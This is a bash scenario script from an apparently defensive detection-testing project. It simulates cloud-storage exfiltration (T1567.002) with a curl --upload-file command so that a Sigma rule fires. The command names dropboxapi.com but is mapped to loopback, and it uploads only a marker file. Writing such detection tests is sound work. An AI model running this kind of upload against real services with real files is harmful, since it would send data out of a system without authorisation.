#!/usr/bin/env bash
# Cloud storage upload scenario (T1567.002): `curl --upload-file` aimed at a storage service.
#
# An intruder sends a stolen file to a storage or file-sharing service they control. The
# Sigma rule rules/sigma/linux/curl_upload_to_cloud_storage.yml fires on the exec of curl
# with an upload option and a command line that names one of those services.
#
# Safety: nothing leaves the machine. `--resolve` maps the service name to 127.0.0.1 before
# curl looks it up, so no DNS query is sent, and the connection goes to a loopback port on
# which nothing listens: curl fails to connect and exits non-zero, which the script
# ignores. The file is a throwaway line of text in a work directory of the scenario.
#
# The rule keys on the command line, not on a transfer, so the failed connection does not
# matter.
#
# Exactly one alert from the Sigma rule: one exec of curl.
#
# Not covered here: an upload to a service the rule does not list, Amazon S3 regional
# endpoints, and an upload by another program than curl (wget, python, rclone).
#
# Usage:
#   1) terminal A: sudo target/release/agent run
#   2) terminal B: ./scenarios/linux/curl-upload-cloud-storage.sh
#   3) expected in terminal A:
#      T1567.002 - Linux curl uploads a file to a cloud storage endpoint

set -euo pipefail

. "$(dirname "${BASH_SOURCE[0]}")/../../lib/common.sh"

require_command curl

make_workdir WORK /tmp synthaea-scenario-upload-
echo "synthaea scenario upload marker" > "$WORK/report.txt"

say "Uploading $WORK/report.txt to a storage service name that resolves to loopback (T1567.002)..."
curl --silent --connect-timeout 2 --upload-file "$WORK/report.txt" \
    --resolve dropboxapi.com:1:127.0.0.1 http://dropboxapi.com:1/2/files/upload || true

done_msg "the T1567.002 alert"
